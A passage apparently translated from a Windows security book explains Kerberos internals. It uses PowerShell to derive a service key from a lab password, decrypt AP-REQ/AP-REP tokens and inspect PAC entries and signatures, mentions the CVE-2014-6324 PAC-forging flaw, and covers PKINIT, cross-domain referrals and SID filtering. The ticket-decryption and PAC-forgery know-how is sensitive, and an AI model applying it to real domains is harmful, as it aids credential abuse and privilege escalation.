默认情况下，该算法使用 4,096 次迭代，并通过将领域的大写形式与客户端名称连接来从主体名称派生盐值。例如，`alice@mineral.local` 将创建盐值 `MINERAL.LOCALalice`，而我们使用的 SPN `HOST/graphite@mineral.local` 将生成 `MINERAL.LOCALhostgraphite`。仅使用 SPN 来派生密钥将产生错误的结果，因此在调用 `Get-KerberosKey` 时，您应明确指定盐值，如下所示：


```
PS> $aes_key = Get-KerberosKey -Password "AlicePassw0rd"
-KeyType AES256_CTS_HMAC_SHA1_96 -NameType SRV_INST
-Principal "HTTP/graphite@mineral.local" -Salt "MINERAL.LOCALalice"
PS> $aes_key.Key | Out-HexDump
CF 30 3E 2D BB FA 29 1D EF 87 C1 79 B2 18 7A AD
D3 38 77 27 51 C2 5E C3 C8 DD D8 01 CC AC 0A A9
```


现在，我们可以将 AP-REQ 身份验证令牌和密钥传递给 `Unprotect-LsaAuthToken` PowerShell 命令，以解密票据和认证器。通过将解密后的身份验证令牌传递给 `Format-LsaAuthToken` 命令，我们可以显示未受保护的信息。由于解密后的票据相当大，我们将分部分检查，从 代码清单 14-8 开始。




```
PS> $ap_req = Unprotect-LsaAuthToken -Token $client.Token -Key $key
PS> $ap_req | Format-LsaAuthToken
<KerberosV5 KRB_AP_REQ>
Options         : None
<Ticket>
Ticket Version  : 5
Server Name     : SRV_INST - HTTP/graphite
Realm           : MINERAL.LOCAL
Flags           : Forwardable, Renewable, PreAuthent, EncPARep
❶ Client Name     : PRINCIPAL - alice
Client Realm    : MINERAL.LOCAL
❷ Auth Time       : 5/12 5:37:40 PM
Start Time      : 5/12 5:43:07 PM
End Time        : 5/13 3:37:40 AM
Renew Till Time : 5/19 5:37:40 PM
```


*代码清单 14-8：基本的解密票据信息*

解密后的票据显示 Realm、客户端主体、票据标志及时间等信息。PreAuthent 与初始预认证有关；Forwardable 与适用的票据转发和委派机制有关。❶ 表示被认证用户的客户端主体名称，并非用于标识目标服务的 SPN。本例中 alice 是客户端主体，HTTP/graphite 是目标服务。认证时间❷、开始时间和结束时间共同描述票据的生命周期。当前票据有效期约为 10 小时；输出中的续订期限是该实验票据的具体值，不应视为所有 Windows 域的默认设置。只有满足 Renewable 标志、当前票据尚有效以及最终续订时间等条件时，才可以续订。

代码清单 14-9展示了票据的下一个组成部分：随机生成的会话密钥。




```
<Session Key>
Encryption Type : ARCFOUR_HMAC_MD5
Encryption Key  : 27BD4DE38A47B87D08E03500DF116AB5
```


*代码清单 14-9：票据会话密钥*

此会话密钥用于加密认证器。客户端和服务器也可能使用它来加密和验证它们后续传输的任何密钥或数据。

之后是一系列授权数据值，服务器可以使用这些值来确定客户端用户的安全属性。其中最重要的是PAC，它包含接收Windows系统构建用户Token对象所需的一切。PAC本身分为多个部分。代码清单 14-10包含其登录信息。




```
<Authorization Data - AD_WIN2K_PAC>
<PAC Entry Logon>
<User Information> ❶
Effective Name   : alice
Full Name        : Alice Roberts
User SID         : S-1-5-21-1195776225-522706947-2538775957-1110
Primary Group    : MINERAL\Domain Users
Primary Group SID: S-1-5-21-1195776225-522706947-2538775957-513
<Groups> ❷
MINERAL\Domain Users            - Mandatory, EnabledByDefault, Enabled
<Resource Groups> ❸
Resource Group   : S-1-5-21-1195776225-522706947-2538775957 ❹
MINERAL\Local Resource          - Mandatory, EnabledByDefault, Enabled, Resource
<Extra Groups> ❺
NT AUTHORITY\Claims Valid       - Mandatory, EnabledByDefault, Enabled
Authentication authority asserted identity - Mandatory, EnabledByDefault, Enabled
<Account Details> ❻
Logon Time       : 5/12 5:37:15 PM
Password Last Set: 5/8 11:07:55 AM
Password Change  : 5/9 11:07:55 AM
Logon Count      : 26
Bad Password #   : 0
Logon Server     : PRIMARYDC
Logon Domain     : MINERAL
Logon Domain SID : S-1-5-21-1195776225-522706947-2538775957 ❼
User Flags       : ExtraSidsPresent, ResourceGroupsPresent
User Account Cntl: NormalAccount, DontExpirePassword
Session Key      : 00000000000000000000000000000000 ❽
```


*代码清单 14-10：登录PAC条目*

登录PAC条目遵循Windows 2000之前Netlogon协议中使用的格式。它以基本用户信息❶开始，例如用户名、SID和主组。接下来是组成员列表，分为三部分：域组❷、资源组❸和额外组❺。对于每个组，显示SID（如果已知则格式化为名称）以及应应用于该组的属性。出于大小原因，域组和资源组SID仅存储最后一个RID值。完整SID通过将此RID添加到登录域SID❼或资源组SID❹来分别派生。额外组列表存储完整SID，因此可以包含具有不同前缀的SID。

组信息之后是关于用户的额外簿记信息，例如他们上次登录和更改密码的时间❻。此部分还包括认证用户的服务器和域的信息，包括域名和SID。用户标志显示额外组和资源组存在于票据中。用户账户控制标志指示账户的属性（在此情况下，用户的密码永不过期）。

最后，有一个由全零组成的空会话密钥❽。只有当KDC未直接认证用户而是使用了另一种认证协议（如NTLM）时，您才会看到非空会话密钥。在这种情况下，该子认证协议的会话密钥将显示在此处；然而，在大多数情况下它将是空的。

代码清单 14-11展示了下一个PAC条目，其中包含用户的声明属性。




```
<PAC Entry UserClaims>
<ActiveDirectory Claim>
ad://ext/cn:88d7f6d41914512a - String - Alice Roberts
ad://ext/country:88d7f5009d9f2815 - String - US
ad://ext/department:88d7f500a308c4a9 - String - R&D
```


*代码清单 14-11：用户声明PAC条目*

如第4章所述，Token对象将这些用户声明作为安全属性公开，它们可以在访问控制过程中发挥作用，通常通过中央访问策略。如果目标SPN是计算机账户而非用户账户，Kerberos票据还将以设备组和设备声明的形式包含客户端设备的信息，如代码清单 14-12所示。




```
<PAC Entry Device>
Device Name      : MINERAL\GRAPHITE$
Primary Group    : MINERAL\Domain Computers
<Groups>
MINERAL\Domain Computers       - Mandatory, EnabledByDefault, Enabled
<Domain Groups>
NT AUTHORITY\Claims Valid      - Mandatory, EnabledByDefault, Enabled
<Extra Groups>
Authentication authority asserted identity - Mandatory, EnabledByDefault, Enabled

<PAC Entry DeviceClaims>
<ActiveDirectory Claim>
ad://ext/cn:88d7f6d41914512a - String - GRAPHITE
ad://ext/operatingSystem:88d7f6d534791d12 - String - Windows Enterprise
```


*代码清单 14-12：设备组和设备声明PAC条目*

与用户声明一样，您通常只会发现这些在中央访问策略中使用。代码清单 14-13显示了额外的簿记条目。




```
<PAC Entry ClientInfo>
Client ID        : 5/12 5:37:40 PM
Client Name      : alice

<PAC Entry UserPrincipalName>
Flags            : None
Name             : alice@mineral.local
DNS Name         : MINERAL.LOCAL
```


*代码清单 14-13：客户端信息和UPN PAC条目*

客户端ID字段应与用户的认证时间匹配。

代码清单 14-14 展示了应用于 PAC 数据以确保其未被篡改的几个签名。如果没有这些签名，用户就可以伪造自己的 PAC，添加任何他们希望 LSA 放入其令牌对象中的组。




```
<PAC Entry ServerChecksum>
Signature Type   : HMAC_MD5
Signature        : 7FEA93110C5E193734FF5071ECC6B3C5

<PAC Entry KDCChecksum>
Signature Type   : HMAC_SHA1_96_AES_256
Signature        : 9E0689AF7CFE1445EBACBF88

<PAC Entry TicketChecksum>
Signature Type   : HMAC_SHA1_96_AES_256
Signature        : 1F97471A222BBCDE8EC717BC
```


*代码清单 14-14：PAC 签名*

第一个签名覆盖整个 PAC。然而，由于签名字段嵌入在 PAC 内部，在计算签名时它们会被替换为零。此签名使用用于加密票证的共享密钥生成。

第二个签名用于验证服务器签名是否由 KDC 签发。此签名仅覆盖服务器部分，并使用 *krbtgt* 用户的加密密钥。要验证该签名，服务器需要将其发送给 KDC，因为它不知道加密密钥。出于性能考虑，当服务器以特权用户（如 *SYSTEM*）身份运行时，通常不执行此验证。

最后一个签名是根据移除 PAC 后的整个票证计算得出的。用于此签名的加密密钥是 *krbtgt* 用户的密钥。此签名使 KDC 能够检测票证的任何篡改，而服务器签名无法覆盖这一点，因为它仅验证 PAC。

> 注意
>
> *Windows 曾面临多个与 PAC 签名验证相关的安全问题。最著名的是 CVE-2014-6324，该问题源于 TGS 接受 CRC32 作为有效的签名机制。由于 CRC32 不具备密码学安全性，且可被轻易暴力破解，攻击者可以创建包含任意所需组（包括完整域管理员组）的有效 PAC。*

代码清单 14-15 展示了已解密 AS-REQ 消息的最后一个组件，即验证器。




```
<Authenticator>
Client Name     : PRINCIPAL - alice
Client Realm    : MINERAL.LOCAL
Client Time     : 5/13 2:15:03 AM
❶ Checksum        : GSSAPI
Channel Binding : 00000000000000000000000000000000
Context Flags   : None
❷ <Sub Session Key>
Encryption Type : ARCFOUR_HMAC_MD5
Encryption Key  : B3AC3B1C31937088B7B1BC880B10950E
❸ Sequence Number : 0x7DDD0DBA
❹ <Authorization Data - AD_ETYPE_NEGOTIATION>
AES256_CTS_HMAC_SHA1_96, AES128_CTS_HMAC_SHA1_96, ARCFOUR_HMAC_MD5
```


*代码清单 14-15：已解密的 AS-REQ 验证器*

验证器包含一些基本的用户信息，以及一个时间戳，指示其在客户端上创建的时间，可用于确认请求是最近的且未被重放给服务。

您可能会注意到一个奇怪的地方：存在一个校验和字段，但它似乎不包含有效的密码学哈希 ❶。这是因为验证器已将此字段重新用于存储附加信息，如类型值 GSSAPI 所示。默认情况下，此字段包含连接的通道绑定（如果指定）以及一些附加标志。在此例中，未设置通道绑定，因此通道绑定字段全为零。如果您像使用 NTLM 时那样指定了 `ChannelBinding` 参数，该字段将看起来像这样：


```
Channel Binding : BAD4B8274DC394EDC375CA8ABF2D2AEE
```


验证器包含一个子会话密钥 ❷，连接可在后续使用。它还包含一个随机生成的序列号 ❸，该序列号与时间戳一起，可以阻止尝试使用相同票证和验证器的重放攻击。最后，验证器可以包含附加的授权数据 ❹。在此例中，数据指定了 `AD_ETYPE_NEGOTIATION` 类型，允许连接尝试将使用的加密算法从 RC4 升级为 AES 加密格式之一。

代码清单 14-15 中使用的 GSSAPI 类型值代表 *通用安全服务应用程序接口（GSSAPI）*，这是一个用于实现网络身份验证协议的通用 API。在 Linux 或 macOS 上，您应使用 GSSAPI 而非 SSPI 来执行 Kerberos 身份验证。RFC2743 和 RFC2744 定义了当前版本的 GSSAPI，而 RFC4121 定义了该协议的 Kerberos 特定实现。

SSPI 与 GSSAPI 基本兼容，通常可以在网络协议文档中找到对要使用的函数的 GSSAPI 名称的引用，尤其是在加密和签名方面。例如，在 GSSAPI 中加密和解密数据，您应分别使用 `GSS_Wrap` 和 `GSS_Unwrap` 函数，而不是 SSPI 的 `EncryptMessage` 和 `DecryptMessage` API。同样，对于签名生成和验证，您应使用 `GSS_GetMIC` 和 `GSS_VerifyMIC`，而不是 `MakeSignature` 和 `VerifySignature`。由于这是一本关于 Windows 安全的书，我们不再深入探讨 GSSAPI 的细节。

### 解密 AP-REP 消息

一旦我们解密了 AP-REQ 消息中的票据和认证器，我们就拥有了解密用于相互认证的 AP-REP 所需的密钥。我们在 代码清单 14-16 中执行此操作。




```
PS> $sesskey = (Unprotect-LsaAuthToken -Token $ap_req -Key $key).Ticket.Key
PS> Unprotect-LsaAuthToken -Token $ap_rep -Key $sesskey | Format-LsaAuthToken
<KerberosV5 KRB_AP_REP>
<Encrypted Part>
Client Time      : 05-14 01:48:39
<Sub Session Key>
Encryption Type : AES256_CTS_HMAC_SHA1_96
Encryption Key  : 76F0794F1F3B8CE10C38CFA98BF74AF5229C7F626110C6302E4B8780AE91FD3A
Sequence Number : 0x699181B8
```


*代码清单 14-16：解密 AP-REP 消息*

我们首先需要从解密后的 AP-REQ 票据中获取会话密钥。使用该密钥，我们可以再次通过 `Unprotect-LsaAuthToken` 解密 AP-REP。在输出中，您可以看到新协商的会话密钥；在本例中，它已从 RC4 升级为 AES 密钥。它还包含一个序列号，以防止重放攻击。

#### 在初始认证中使用公钥

密码认证方式的安全性受密码强度及密钥派生机制影响。即使协议不直接传输密码，仍需要通过适当的密码策略、现代加密类型和凭据保护措施抵御离线密码猜测等风险。Kerberos 并非只能依赖密码进行初始认证：公钥初始身份验证（PKINIT）提供了另一种建立初始认证信任的方式。

PKINIT（Public Key Cryptography for Initial Authentication in Kerberos）扩展 AS 交换，通过公钥认证及密钥建立机制替代常规密码预认证。证书式 PKINIT 可以利用 X.509 证书和相应私钥证明客户端身份；智能卡只是 Windows 中的一种典型私钥载体。具体凭据形式、账户映射及用户交互要求由部署方式与 Windows 实现决定。

在初始 AS-REQ 中，客户端使用证书关联的私钥签署 PKINIT 规定的认证数据，并提供相关证书和协议数据。证书是公开的身份绑定信息，真正生成签名的是私钥，而不是公钥证书。KDC 可以验证签名，从而证明客户端持有相应的私钥，并检查 PKI 策略是否允许该证书（例如，确保其具有正确的根证书颁发机构和扩展密钥用法（EKU））。

检查通过后，客户端与 KDC 通过 Diffie-Hellman 密钥协商或受公钥保护的密钥传递机制建立 AS 回复密钥。客户端验证 KDC 的身份及回复，再使用该密钥打开 AS-REP 的客户端回复部分，取得 TGT 会话密钥。TGT 的加密部分仍由票据接收方的长期密钥保护。Windows 在适用的 PKINIT 场景中还定义了独立保护的 PAC 凭据缓冲区（PAC_CREDENTIAL_INFO），以支持相关兼容性需求；这不是所有 PAC 的必备组成，也不意味着普通服务能够读取用户的长期凭据。PKINIT 的基本交换参见 RFC 4556，Windows 扩展参见 MS-PKCA、MS-PAC。

##### 补充原理：PKINIT 究竟改变了哪一层？

普通密码初始认证与 PKINIT 的区别集中在 AS 交换中的身份证明和 AS 回复密钥建立方式。PKINIT 不会把后续 Kerberos 票据整体改为公钥加密，也不需要应用服务逐一验证用户证书。

![密码初始认证与 PKINIT 的两种入口](./image/diagrams/kerberos-pkinit-as-exchange.svg)

*补充示意图：两种初始认证方式建立 AS 回复密钥后，进入相同的 TGT、TGS 与 AP 认证体系。图中两个入口是替代关系。*

对于证书式认证，KDC 需要区分至少三项判断：证书链和用途是否可信、客户端是否持有对应私钥、证书或公钥身份能否依据适用映射规则安全关联到目标 AD 账户。拥有一张可读取的公开证书并不等于掌握其私钥；证书链验证通过也不自动证明它可以映射到任意域账户。

客户端同样需要验证 KDC 的身份及回复。完成这一过程后，客户端使用本次初始认证建立的回复密钥取得 TGT 会话密钥。此时应明确三类不同密钥的职责：

- 私钥及公钥认证相关密钥：用于初始认证和密钥建立。
- AS 回复密钥：保护 AS-REP 中面向客户端的加密数据。
- TGT 会话密钥：用于取得后续服务票据，不等同于 AS 回复密钥。

Windows 的证书映射规则与安全加固会随系统版本和更新变化；排查应结合当前部署的受信任 CA、证书用途、私钥可用性、账户映射及 KDC 策略，而不是仅根据证书中的显示名称判断身份。

参考：[RFC 4556](https://www.rfc-editor.org/rfc/rfc4556.html)、[MS-PKCA](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pkca/)、[PAC_CREDENTIAL_INFO](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/cc919d0c-f2eb-4f21-b487-080c486d85fe)。

接下来，我们将探讨与 Kerberos 服务认证相关的另一个主题：它如何跨域信任边界工作。

### 跨域身份验证

第 10 章介绍了域与林之间的信任。对于 Kerberos，信任关系可以使源域中的主体通过受支持的跨域票据路径访问目标域服务，但访问仍取决于目标服务及资源的授权规则。本节以同一林内的跨域身份验证为例。

Kerberos 身份验证还可以跨林进行，或与其他符合 Kerberos 规范的实现互操作。原书示例侧重林内认证；下文补充跨信任边界的一般票据处理及授权限制，具体跨平台配置则不在本节展开。

图 14-6 展示了示例 *MINERAL* 域中的客户端访问 *SALES* 域内服务时，跨域 Kerberos 身份验证的基本过程。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure14-6.webp)

图 14-6：跨域 Kerberos 身份验证概览

客户端已经具有 *MINERAL* 域的 TGT。它向本域票据授予服务（Ticket-Granting Service，TGS）请求面向 `HTTP/WEB.SALES` 的服务票据❶。由于目标服务属于另一个域，本域 KDC 需要确定通往相应域的引用路径，而不是直接以本域服务的方式签发目标票据。

在本例中，KDC 可以利用目录及全局编录中的服务主体名称信息定位 *SALES* 域。实际的目标领域识别还取决于服务名称、信任关系及具体的 KDC 查找规则。

当存在适用的直接域间信任时，本域 KDC 可以返回面向目标 Realm 的引用 TGT（Referral TGT）❷。它的服务主体标识目标 Realm 的票据授予服务，而票据由当前 KDC 签发；票据中的客户端身份仍代表原账户域的用户。引用 TGT 由相应域间密钥保护，面向接收域的 KDC，不是最终面向 HTTP/WEB.SALES 的服务票据。

客户端使用引用 TGT 及对应的会话密钥向 *SALES* 域的 TGS 发起新的 TGS 请求❸。目标域 KDC 使用相应域间密钥处理引用票据，验证 TGS 认证交换，并检查适用的信任及授权数据规则。若信任路径还需要经过其他 Realm，客户端可以继续使用下一跳引用 TGT 取得后续票据。它不需要向每个中间域重新提交用户密码，也不会在每个中间域创建新的普通用户账户。

Windows Kerberos 的特权属性证书（Privilege Attribute Certificate，PAC）包含供授权使用的信息，例如账户及组相关 SID。目标域 KDC 在处理跨域请求时，根据适用的信任约束和资源域组规则处理授权信息，并将相应 PAC 放入最终面向目标服务的服务票据❹。该服务票据使用目标服务对应的长期密钥保护，与之前使用域间信任密钥保护的引用 TGT 不同。

> **注意**
>
> PAC 中的授权信息必须依据具体的信任类型及安全策略进行验证和处理。SID Filtering（SID 筛选）限制跨边界可以采信的 SID；它不是删除所有非账户域 SID 的统一规则。下文将从安全边界和资源授权的角度说明其作用，并区分 SID 筛选与选择性身份验证。

客户端最终将目标服务票据连同相应认证器提交给 *SALES* 域中的服务❺。服务根据协议规则验证票据和认证器，并利用相应授权数据构造安全上下文。随后资源访问仍需经过适用的授权检查；持有有效服务票据本身并不等同于获得该服务上的全部权限。

如果账户域与服务域之间不存在直接信任，则可能需要沿可传递的信任路径依次取得引用 TGT。例如，*ENGINEERING* 域的用户访问 *SALES* 域服务时，可以先向 *ENGINEERING* 域 KDC 取得面向林根域 *MINERAL* 的引用 TGT，再向 *MINERAL* 域 KDC 请求面向 *SALES* 的引用 TGT，最终由 *SALES* 域 KDC 签发目标服务票据。

多次跨域引用会增加额外的 KDC 交互。在具有多个域的林中，快捷信任（Shortcut Trust）可以缩短某些认证路径，使适用的域间引用无需逐级经过原有路径中的所有中间域。快捷信任优化的是认证路径，不会自动授予资源权限。

![Kerberos 跨域认证：三类票据](./image/diagrams/kerberos-cross-domain-ticket-types.svg)

*补充示意图：以同一林内具有适用直接信任的两个域为例。原始 TGT、引用 TGT 与最终服务票据面向不同接收方，并由不同类型的长期密钥保护。*


#### 补充原理：跨域票据的签发者与接收者

Kerberos 的跨 Realm 服务定位不等同于普通 DNS 解析，也不同于 LDAP Referral。LDAP Referral 表示目录请求应转向其他目录服务端点；Kerberos Referral 则是认证协议中使用的引用机制。对于服务引用，客户端可以根据 KDC 返回的跨 Realm TGT，沿适用认证路径继续请求最终服务票据。RFC 6806 还规定了名称规范化及客户端 Realm 引用机制，应与这里的服务票据引用区分。

以账户域 engineering.example.test 与资源域 sales.example.test 通过林根域 example.test 形成适用路径为例。为方便阅读，以下使用常见的大写 Realm 表示法，省略实际会话密钥、时间字段及其他协议数据。

| 票据 | 签发 KDC | 主要接收者 |
| --- | --- | --- |
| 账户域的普通 TGT | ENGINEERING.EXAMPLE.TEST | 账户域 KDC |
| 第一跳 Referral TGT | ENGINEERING.EXAMPLE.TEST | EXAMPLE.TEST 的 KDC |
| 第二跳 Referral TGT | EXAMPLE.TEST | SALES.EXAMPLE.TEST 的 KDC |
| 最终服务票据 | SALES.EXAMPLE.TEST | 目标服务 |

每一跳的票据具有适用的接收者及密钥范围。Kerberos 票据的服务主体名称、签发 Realm、客户端身份所属 Realm 和 transited 字段承担不同职责；其中 transited 表达跨 Realm 认证经过的相关领域信息，不能把目标 Realm 误认为用户账户所属 Realm。信任路径中的中间 KDC 可以按协议规则处理此前的票据和授权信息，但不会仅凭自己位于路径中就自动获得目标服务密钥或授予目标资源访问权。

快捷信任可能减少引用次数。林信任的路径还受对方林名称后缀及域信息的约束。成功发现对端 DC、存在可用的 TDO 与成功完成跨 Realm 的票据交换是不同条件。判断失败原因时，应区别服务名称定位、信任路径、密钥及票据验证、安全边界策略和资源 ACL，不应把所有跨域失败都归因于 DNS。

参考：[RFC 4120，第 1.2 节和第 3.3.3.2 节](https://www.rfc-editor.org/rfc/rfc4120.html)、[RFC 6806，第 8、9 节](https://www.rfc-editor.org/rfc/rfc6806.html)、[MS-KILE：Cross-Domain Trust and Referrals](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-kile/bac4dc69-352d-416c-a9f4-730b81ababb3)。

#### 补充原理：PAC 的结构与域间授权边界

PAC（Privilege Attribute Certificate，特权属性证书）是 Windows Kerberos 传递授权信息的结构，不是票据本身，也不是访问令牌。RFC 4120 定义票据的 AuthorizationData 容器；Microsoft 的 MS-KILE 和 MS-PAC 规范则定义了 Windows 如何在其中携带和处理 PAC。

从结构上看，PAC 由头部、缓冲区描述符和各类数据缓冲区组成。不同版本及票据场景可能具有不同的缓冲区组合。理解 PAC 时，不应假设每张票据一定包含所有类型的内容。

| 逻辑组成 | 主要含义 |
| --- | --- |
| PAC 头部及缓冲区描述符 | 描述版本、缓冲区数量、类型、长度及位置 |
| 登录信息（Logon Information） | 账户所属域、用户及组相关标识符和属性等授权信息 |
| 客户端及身份相关信息 | 帮助接收方关联票据、账户身份及认证上下文 |
| 声明及设备相关信息 | 在支持且适用的环境中表达用户或设备声明及相关信息 |
| 校验与签名信息 | 包含服务端签名、KDC 签名及适用的扩展 KDC 签名；另有 Ticket Signature 用于保护票据主体（不含 PAC）的完整性 |

**PAC 签名不是一种单一的“PAC Hash”。** Windows 定义了几种用途不同的签名结构，它们使用的密钥、覆盖的数据以及验证主体都不同：

| 签名 | 覆盖的数据 | 使用的密钥 | 主要验证者与目的 |
| --- | --- | --- | --- |
| Ticket Signature（`PAC_TICKET_CHECKSUM`，类型 `0x10`） | 票据的 `EncTicketPart`，计算时排除 PAC 本身 | KDC 的 `krbtgt` 密钥 | 由 KDC 验证票据主体是否被非 KDC 修改；它不是对 PAC 内容本身签名 |
| Extended KDC Signature（类型 `0x13`） | 整个 PAC | KDC 的 `krbtgt` 密钥 | 让其他 KDC 检测 PAC 是否被非 KDC 修改；适用于票据未由 `krbtgt` 或信任账户密钥加密的场景 |
| Server Signature（类型 `0x06`） | 整个 PAC，按规范将签名字段置零后计算 | KDC 与目标服务共享的长期密钥 | 由目标服务验证 PAC 的完整性，确认 PAC 与发给该服务的票据一致 |
| KDC Signature（类型 `0x07`） | Server Signature 字段本身 | KDC 的 `krbtgt` 密钥 | 由其他 KDC 验证 Server Signature 的来源；它是对 Server Signature 的反签名，不是直接对整个 PAC 再算一次哈希 |

签名生成顺序也有意义：先计算 Ticket Signature；再计算 Extended KDC Signature；随后计算 Server Signature；最后计算 KDC Signature。KDC Signature 依赖 Server Signature，因此必须最后生成。Extended KDC Signature 与 Server Signature 的签名字段会按规范置零后再计算，不能简单地把四个值当作彼此独立的哈希。 对于 RODC，KDC 签名使用该 RODC 对应的 `krbtgt_<number>` 密钥，而不是任意可写 DC 的 `krbtgt` 密钥；PAC_SIGNATURE_DATA 还可以包含 `RODCIdentifier`，用于标识签发该签名的 RODC。Ticket Signature 和 Extended KDC Signature 也不是每张票据都必须出现，规范对未使用 `krbtgt` 或信任账户密钥加密的票据规定了相应的包含要求。

这些签名并不意味着每个接收方都验证所有签名。服务端通常凭服务账户密钥验证 Server Signature；KDC 使用 `krbtgt` 密钥验证相应 KDC 签名及票据签名。是否执行额外的 PAC 验证，还受服务运行上下文、协议路径和 Windows PAC 验证策略影响。PAC 中存在签名字段，与目标服务一定执行完整 KDC PAC 验证，是两件不同的事。参见 [MS-PAC：Generation of PAC Signatures](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/e64cd395-0177-48cc-9b8f-57b5f55c5afa)、[Ticket Signature](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/76c10ef5-de76-44bf-b208-0d8750fc2edd)、[Extended KDC Signature](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/9cf6f6ad-6b76-44b3-aefa-901aa1ff5a08)、[Server Signature](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/a194aa34-81bd-46a0-a931-2e05b87d1098) 和 [KDC Signature](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/3122bf00-ea87-4c3f-92a0-91c0a99f5eec)。

![Kerberos PAC 四类签名的覆盖范围与密钥](./image/diagrams/kerberos-pac-signature-roles.svg)

*补充示意图：四类签名保护的数据范围与密钥持有者不同；生成顺序不能互换。*

![Kerberos 票据内的 PAC 结构](./image/diagrams/kerberos-pac-structure.svg)

*补充示意图：PAC 位于票据加密部分的授权数据内，各缓冲区承载不同类型的信息。图中展示逻辑层级，不是精确字节布局，也不表示所有缓冲区必须同时存在。*

**从域 SID 到授权身份**

AD 账户的安全标识符（SID）通常由域标识部分与相对标识符（RID）组成。组成员身份并非只有一串显示名称；Windows 需要能够跨计算机及域准确区分这些安全主体。PAC 通过相应数据结构表达用户、域及组标识符，接收方据此识别可用于授权的主体身份。

例如，账户域中的 Alice 属于某个全局组，资源域中的共享文件夹又通过资源域本地组授予访问权限。账户域的组身份信息、资源域适用的组成员关系及目标服务器的本地授权条件必须在正确的边界上处理。仅知道某个组的名称或知道用户已经登录，并不足以判断该文件的有效权限。

**跨域信任不是共享全部密钥**

跨域认证中，信任路径使目标域能够接受经过适用信任密钥保护的引用凭据。目标域不会因为这种信任而自动获得账户域全部服务的长期密钥，也不会将引用票据直接作为任意应用服务的认证凭据。

授权信息跨越信任边界时，还要遵循相应的 SID 筛选（SID Filtering）、声明转换（Claims Transformation）以及其他信任策略。不同信任类型具有不同处理规则，不应将所有跨域身份信息视为无条件可信。若适用条件不满足，即使源域内的初始认证成功，跨域认证或后续授权仍可能失败。

**三个独立的安全判断**

- 票据和认证器验证：接收方确认凭据及当前认证交换符合协议要求。
- 授权数据处理：根据票据、PAC 签名校验及信任边界规则确定可以采信的身份信息。
- 资源授权：目标系统将有效身份与本地策略、资源安全描述符及访问请求结合，决定是否授予访问。

PAC 携带身份与授权信息，但它不会替代资源服务器上的访问检查。组成员关系变化、旧票据以及已建立的安全上下文也具有不同的更新周期。排查权限问题时应区分目录状态、票据中的授权信息和当前有效访问令牌。

参考：[MS-PAC：Overview](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/54d570b1-fc54-4c54-8218-f770440ec334)、[PAC_INFO_BUFFER](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/3341cfa2-6ef5-42e0-b7bc-4544884bf399)、[SID Filtering and Claims Transformation](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)、[MS-KILE](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-kile/)。

##### SID 筛选、选择性身份验证与资源授权

从其他域接收的 PAC 即使具有符合协议要求的保护，也不能因此将其中所有授权声明视为本域无条件认可的身份。信任建立了可以接受哪些认证机构声明的关系；信任边界的规则进一步决定允许传播哪些身份数据、允许向哪些目标认证。资源授权仍由目标系统根据有效安全上下文执行。

![跨信任边界的认证与授权判断](./image/diagrams/cross-trust-authorization-boundary.svg)

*补充示意图：以跨林访问为例，资源域 KDC 按信任规则处理引用凭据及 PAC，并在适用选择性身份验证策略时检查目标服务账户的认证许可。目标服务取得经认证的安全上下文后，另行执行资源授权。图示为逻辑依赖，不代表每次 TGS 请求固定的内部检查顺序。*

**SID Filtering（SID 筛选）**

SID 筛选约束来自信任边界另一侧的授权数据。MS-PAC 按边界类型和 SID 类别定义处理规则，例如林内、跨林、外部以及具有隔离约束的信任边界。对于普通跨林信任，接收方不能仅凭外部 PAC 声称某个 SID 就将其当作本林的可信安全身份。某些 SID 会被筛除，某些无效授权数据还会导致认证请求被拒绝。并不是简单地按照是否与账户域 SID 前缀相同判断所有字段。

历史 SID（sIDHistory）是支持账户迁移的目录属性，可以让迁移后的主体在适用条件下继续匹配仍引用旧 SID 的访问控制规则。它属于账户数据，而 PAC 的 ExtraSids 是协议授权信息中的额外 SID 集合；二者不是同一个字段。ExtraSids 中还可能有其他来源的 SID。是否接受其中的 SID 仍受实际信任边界规则限制，不能以是否存在 sIDHistory 单独判断某项访问权。

**Selective Authentication（选择性身份验证）**

选择性身份验证进一步限定跨信任主体可以向哪些目标认证。采用普通林范围认证方式时，主体可以在适用信任条件下尝试向资源林服务认证，但并非自动得到资源权限；采用选择性身份验证时，还需满足相应目标账户上的 Allowed to Authenticate（允许进行身份验证）权限等约束。

在 Windows Kerberos 的适用跨组织信任处理中，目标 KDC 会对目标服务对应的 AD 账户安全描述符执行认证许可检查。它是目录对象上的权限，通常涉及承载服务的计算机账户，也可能涉及其他服务账户。这个检查与用户是否能读取文件、连接数据库或访问应用功能不同。如果检查失败，服务票据请求可能被策略拒绝；通过这一检查也仅表示满足相应认证条件，而非拥有目标服务的全部操作权限。

**外部身份如何参与本域的资源授权**

假设账户林的 Alice 需要读取资源林的一份报表。资源林可以通过适用的组成员关系，把外部账户或组关联至本域的域本地安全组。在 AD 目录中，foreignSecurityPrincipal 对象可以用于引用外部安全主体，通常位于 ForeignSecurityPrincipals 容器，并通过其 objectSid 表示外部身份。它不会为 Alice 在资源域创建一个新的本地登录密码，也不表示已经授予资源访问。

资源林在适用认证与授权上下文构造过程中处理外部身份、资源域组成员关系及本地身份属性。最终，文件服务使用适用有效令牌与文件或共享的访问控制规则进行访问判断。即使 Alice 已经通过跨林认证，只要没有适用的读取许可，文件访问仍可失败。反过来，文件 ACL 中存在 Alice 或其组的 SID，也不保证她一定能够通过信任边界的认证条件。

因此管理跨林访问时，需要分别检查信任配置及密钥状态、允许采信的身份数据、目标的认证许可、资源侧组成员关系和最终 ACL。信任不是委派：允许另一个域的用户向服务认证，并不等于该服务获得代表用户访问其他服务的委派权限。

